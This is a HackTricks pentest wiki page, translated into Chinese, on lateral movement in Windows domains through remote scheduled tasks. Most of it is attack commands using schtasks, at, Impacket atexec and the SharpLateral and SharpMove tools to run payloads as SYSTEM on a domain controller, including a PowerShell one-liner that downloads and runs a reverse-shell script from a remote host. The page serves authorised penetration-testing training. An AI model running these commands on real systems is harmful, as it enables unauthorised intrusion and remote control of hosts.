# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>工作原理

拥有 Windows 主机的管理员访问权限后，操作者可以远程创建并启动计划任务。`/S` 选项用于选择远程主机，`/U` 和 `/P` 在需要时提供创建任务所需的凭据，而 `/RU` 用于选择运行任务的帐户。由 `/TR` 引用的命令必须存在于远程系统上。<sup>[[1]](#references)</sup>

较旧的 `at` 命令也可以在远程主机上安排命令，只要 Schedule 服务正在运行。它会以服务帐户（通常是 `SYSTEM`）的身份执行计划作业：<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

创建任务，然后启动任务：

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

例如：

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

要创建每周重复执行的任务，请使用有效的每周计划，并明确指定星期几：

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

任务操作也可以直接调用 PowerShell。以下实验示例会下载并运行脚本；请仅将有效载荷托管在获准用于评估的基础设施上：

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket 的 `atexec.py` 可通过 Task Scheduler 服务自动执行远程命令，并支持使用密码、NTLM 哈希或 Kerberos 进行身份验证。<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>通过 SMB 使用 Impacket `atexec`

通过任务计划程序执行命令（通过 SMB 使用 _\pipe\atsvc_）。\
在 **kali** 中，它位于 /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral 和 SharpMove

SharpLateral 提供了一种计划任务执行方法：<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove 提供了另一种 Task Scheduler 实现：<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

有关[**在此处了解 schtasks 与银票证的用法**](../active-directory-methodology/silver-ticket.md#host)的更多信息。

使用后请删除测试任务：

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft Learn - schtasks 创建](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - `at` 命令](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
